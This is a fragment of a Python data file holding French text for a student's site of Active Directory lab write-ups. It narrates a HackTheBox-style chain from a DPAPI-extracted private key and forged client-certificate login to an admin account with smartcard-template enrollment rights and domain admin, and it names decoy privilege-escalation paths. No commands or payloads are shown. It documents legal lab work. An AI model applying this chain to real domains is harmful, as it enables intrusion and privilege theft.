                "Avec la clé privée sortie de DPAPI, le chemin voulu n'est plus une hypothèse, c'est une file d'étapes : apparier CN=webmail-access avec sa clé récupérée dans un PFX, le présenter au front derrière certificat (certauth.sts est la plaque de ce mur 403, et le mur n'a jamais varié parce qu'il n'a jamais vérifié de mots de passe), et entrer en w.zhang. La boîte mail est l'endroit où w.zhang devient w.zhang.adm — seul compte avec les droits d'enrollment sur HTBA-SmartcardLogon, le template qui frappe une smartcard pour le logon de domaine. Le smartcard logon referme la boucle vers domain admin. Les alternatives plantées dans l'annuaire, b.miller avec DnsAdmins pour un chemin DC SYSTEM, et svc_wic avec SeRelabelPrivilege par GPO, sont les leurres sur lesquels on est censé perdre un après-midi.",
                "Le hunt est tombé à court de lab avant de tomber à court de chemin : la rotation d'instance a tué le tunnel avec le PFX à moitié assemblé. Les deux flags ci-dessous restent redacted volontairement — la chaîne qui y mène est documentée, les mériter est laissé en exercice sur une instance fraîche.",
            ],
            "flag": "user.txt / root.txt — REDACTED",
        },
    ],
}

HOME = {
    "kicker": "Hamza El Mourabit — étudiant en ingénierie de la sécurité offensive",
    "tagline": "writeups de labs AD",
    "term": [
        "lwa7ch@kali:~$ whoami",
        "chercheur en sécurité offensive. Je chasse des labs AD et",
        "je publie tout : sorties de commandes réelles, timings,",
        "impasses, et les octets exacts de chaque chaîne.",
        "lwa7ch@kali:~$ ls writeups/",
    ],
    "now_label": "en chasse actuellement",
    "now_text": "HTB Handler (insane) — chaîne certificat-roaming, flags en attente",
    "stats": "2 labs · 32 captures de terminal · EN / FR / AR",
    "cta_label": "lire le dernier hunt",
    "spoiler": "Avertissement : ces writeups contiennent les solutions complètes, les flags et des credentials de lab. Toutes les cibles sont des plateformes de lab CTF légales.",
    "foot_note": "Captures de terminal rendues avec pyclishot. Site construit à la main, sans framework.",
    "w1_desc": "Un workgroup de deux 2012 R2 standalone où chaque attaque Windows classique est morte par design. Partage inscriptible via Guest, bait SCF, un crack en trois secondes, puis un oracle 8.3 vers une lecture de fichier à l'aveugle.",
    "w2_desc": "Domaine durci de tier insane : NTLM off, zéro edge de graphe, et un certificat client qui dort dans LDAP derrière DPAPI. Hunt documenté tel qu'il se tient — avec la chaîne voulue reconstruite de bout en bout.",
}
